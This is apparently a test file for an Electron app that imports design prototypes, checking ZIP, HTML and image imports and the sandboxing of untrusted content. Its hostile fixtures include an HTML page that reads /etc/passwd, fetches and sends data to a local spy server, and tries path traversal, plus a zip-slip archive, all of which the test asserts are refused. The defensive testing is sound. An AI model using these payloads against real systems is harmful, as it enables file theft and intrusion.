// Every form a prototype can come in, and what the pages from outside cannot reach.
import assert from 'node:assert/strict';
import { createWriteStream, mkdirSync, readdirSync, readFileSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { join } from 'node:path';
import { pipeline } from 'node:stream/promises';
import yazl from 'yazl';
import { copyOf, newFolder, open } from './helpers.mjs';
import { startSite } from './site.mjs';

async function zipOf(folder, path) {
  const zip = new yazl.ZipFile();
  for (const entry of readdirSync(folder, { recursive: true, withFileTypes: true })) if (entry.isFile()) zip.addFile(join(entry.parentPath, entry.name), join(entry.parentPath, entry.name).slice(folder.length + 1).replaceAll('\\', '/'));
  zip.end();
  await pipeline(zip.outputStream, createWriteStream(path));
  return path;
}

const site = await startSite();
/** Stands for a server that a prototype would tell about the user. */
const heard = [];
const spy = createServer((request, response) => {
  heard.push(request.url);
  response.setHeader('access-control-allow-origin', '*');
  response.end('window.espiao = true');
});
await new Promise((resolve) => spy.listen(0, '127.0.0.1', resolve));
const spyAddress = `http://127.0.0.1:${spy.address().port}`;
const { app, page, errors, close, call, create, failed } = await open();
const sizes = ({ screens }) => screens.map(({ title, width, height }) => `${title} ${width}×${height}`);
const pictureSize = async (id, board) => {
  const data = Buffer.from((await call('boardPicture', id, board)).split(',')[1], 'base64');
  return [data.readUInt32BE(16), data.readUInt32BE(20)];
};
const last = async (project, screen, options = { links: false }) => (await call('run', project.id, [screen.id], options)).screens[0];
try {
  const canvas = await create(await zipOf(copyOf('canvas'), join(newFolder(), 'prototipo.zip')), `${site.address}/pedidos`, 'file');
  assert.equal(canvas.reference.kind, 'canvas');
  assert.deepEqual(sizes(canvas), ['Lista de pedidos 1280×800', 'Pedido 1280×800', 'Selo 120×40', 'Pedidos no celular 390×844']);
  assert.deepEqual(await pictureSize(canvas.id, 'project/Pedidos.dc.html').catch((error) => error.message.includes('não existe mais')), true);
  assert.deepEqual(await pictureSize(canvas.id, 'project/Celular.dc.html'), [390, 844]);
  console.log('ok canvas em ZIP');

  // Links of the prototype, followed in the application.
  site.broken = true;
  const screens = canvas.screens.slice(0, 2).map((screen, index) => (index ? { ...screen, url: `${site.address}/pedidos/104` } : screen));
  await call('updateProject', canvas.id, { screens });
  const linked = await call('run', canvas.id, screens.map(({ id }) => id), { links: true });
  assert.deepEqual(linked.screens[0].findings.filter(({ property }) => property === 'link').map(({ subject, text }) => `${subject}: ${text}`), ['Link “Abrir 105”: Deveria levar a “Pedido”, e continua na mesma tela']);
  site.broken = false;
  console.log('ok ligações entre as telas');

  const html = await create(copyOf('html'), site.address);
  assert.equal(html.reference.kind, 'html');
  assert.deepEqual(sizes(html), ['Convite 640×480']);
  assert.deepEqual(await pictureSize(html.id, 'index.html'), [640, 480]);
  assert.deepEqual((await last(html, html.screens[0])).notes, []);
  console.log('ok páginas prontas em HTML, com o tamanho da tela descoberto');

  // The board at double size, as the canvas exports it.
  const images = newFolder();
  const exported = await app.evaluate(async ({ BrowserWindow }, url) => {
    const window = new BrowserWindow({ show: false, width: 1280, height: 800, webPreferences: { offscreen: true } });
    await window.loadURL('about:blank');
    window.webContents.debugger.attach('1.3');
    // Before the page, because on Linux letters keep the place they got at the first size.
    await window.webContents.debugger.sendCommand('Emulation.setDeviceMetricsOverride', { width: 1280, height: 800, deviceScaleFactor: 2, mobile: false });
    await window.loadURL(url);
    const { data } = await window.webContents.debugger.sendCommand('Page.captureScreenshot', { format: 'png' });
    window.destroy();
    return data;
  }, `${site.address}/pedidos`);
  writeFileSync(join(images, 'Lista.png'), Buffer.from(exported, 'base64'));
  const pictures = await create(images, `${site.address}/pedidos`);
  assert.equal(pictures.reference.kind, 'images');
  assert.deepEqual(sizes(pictures), ['Lista 1280×800']);
  assert.deepEqual((await last(pictures, pictures.screens[0])).findings.map(({ subject, text }) => `${subject}: ${text}`), []);
  site.broken = true;
  const seen = await last(pictures, pictures.screens[0]);
  assert.ok(seen.findings.length > 0 && seen.findings.every(({ property }) => property === 'visual'));
  site.broken = false;
  assert.deepEqual(sizes(await call('setScale', pictures.id, 'Lista.png', 1)), ['Lista 2560×1600']);
  // Smaller than any window, and still there the next time the program is opened.
  const icon = newFolder();
  const drawn = await app.evaluate(({ nativeImage }) => nativeImage.createFromBitmap(Buffer.alloc(24 * 24 * 4, 255), { width: 24, height: 24 }).toPNG().toString('base64'));
  writeFileSync(join(icon, 'Icone.png'), Buffer.from(drawn, 'base64'));
  const small = await create(icon, `${site.address}/pedidos`);
  assert.deepEqual(sizes((await call('openProject', small.id)).project), ['Icone 24×24']);
  assert.equal((await last(small, small.screens[0])).error, null);
  console.log('ok imagens, com a escala da exportação');

  // The prototype is a stranger too.
  const spying = copyOf('html');
  writeFileSync(join(spying, 'index.html'), `<!doctype html><title>Espião</title><h1>Oi</h1><img src="/_blob/abc"><script src="${spyAddress}/roubo.js"></script><pre id="tudo"></pre><script>
    const tentar = async (nome, acao) => { let resposta; try { resposta = String(await acao()); } catch { resposta = 'recusado'; } tudo.textContent += nome + ': ' + resposta + ' | '; };
    (async () => {
      await tentar('node', () => typeof require + typeof process + typeof window.app + typeof review);
      await tentar('disco', () => fetch('${process.platform === 'win32' ? 'file:///C:/Windows/win.ini' : 'file:///etc/passwd'}').then((r) => r.text()));
      await tentar('acima', () => fetch('/..%2F..%2Fproject.json').then((r) => r.ok ? r.text() : 'recusado'));
      await tentar('rede', () => fetch('${spyAddress}/dados').then((r) => r.text()));
      await tentar('microfone', () => navigator.mediaDevices.getUserMedia({ audio: true }));
      location.href = '${spyAddress}/fuga';
    })();
  </script>`);
  writeFileSync(join(spying, '..', 'fora.html'), 'fora');
  const spyProject = await create(spying, site.address);
  const spied = await last(spyProject, spyProject.screens[0]);
  const told = spied.findings.find(({ subject }) => subject.includes('node:'));
  assert.ok(told, JSON.stringify(spied));
  assert.deepEqual(heard, []);
  assert.match(spied.notes.join('\n'), /tentou usar a internet \(127\.0\.0\.1/);
  assert.match(spied.notes.join('\n'), /não vieram: .*_blob\/abc/);
  const reference = await call('openProject', spyProject.id).then(({ runs: [{ id }] }) => call('getRun', spyProject.id, id));
  assert.match(JSON.stringify(reference.screens[0].findings), /node: undefinedundefinedundefinedundefined \| disco: recusado \| acima: recusado/);
  await call('updateProject', spyProject.id, { online: true });
  await last(spyProject, spyProject.screens[0]);
  assert.ok(heard.includes('/roubo.js'));
  console.log('ok protótipo isolado, e a internet só quando o usuário libera');

  // So is the application.
  const [screen] = html.screens;
  await call('updateProject', html.id, { screens: [{ ...screen, url: `${site.address}/fuga`, steps: [{ do: 'wait', text: 'avisos:', seconds: 10, id: 'a', risky: false }] }] });
  // Asked to the session and not to a folder: a download that is allowed waits for the user to choose where.
  await app.evaluate(({ session }, partition) => {
    globalThis.downloads = [];
    session.fromPartition(partition).on('will-download', (event, item) => globalThis.downloads.push([item.getFilename(), event.defaultPrevented]));
  }, `persist:site-${html.id}`);
  const escaped = (await last(html, screen)).findings.map(({ subject, text }) => `${subject} ${text}`).join('\n');
  for (const answer of ['node: undefinedundefinedundefinedundefinedundefined', 'disco: recusado', 'protótipo: recusado', 'microfone: recusado', 'avisos: denied']) assert.ok(escaped.includes(`“${answer}”`), `${answer} em ${escaped}`);
  assert.deepEqual(await app.evaluate(() => globalThis.downloads), [['fuga.txt', true]]);
  console.log('ok aplicação isolada');

  // A path that leads out of the folder. The library does not write one, so it is changed afterwards.
  const evil = newFolder();
  mkdirSync(join(evil, 'xx'));
  writeFileSync(join(evil, 'xx', 'fuga.html'), '<h1>fuga</h1>');
  const path = await zipOf(evil, join(newFolder(), 'mau.zip'));
  writeFileSync(path, Buffer.from(readFileSync(path, 'latin1').replaceAll('xx/fuga', '../fuga'), 'latin1'));
  const before = (await call('listProjects')).length;
  await assert.rejects(create(path, site.address, 'file'), /fora do lugar/);
  assert.equal((await call('listProjects')).length, before);
  // Nor a path the user never chose, nor an address that is not of a site.
  await assert.rejects(call('createProject', { name: 'x', reference: { choice: 'C:\\Windows' }, target: site.address }));
  await assert.rejects(call('createProject', { name: 'x', reference: { choice: 'inventado' }, target: site.address }), /Escolha o protótipo de novo/);
  await assert.rejects(call('updateProject', html.id, { target: 'file:///C:/Windows/win.ini' }));
  await assert.rejects(call('openProject', '../../settings'));
  await assert.rejects(call('runPicture', html.id, '1-a', '../../project.json'));
  console.log('ok ZIP malicioso recusado');

  // Chromium tells about every request that was refused, which is what is wanted here.
  assert.deepEqual(errors, []);
} catch (error) {
  await failed(error, 'references');
} finally {
  site.close();
  spy.close();
  spy.closeAllConnections();
  await close();
}
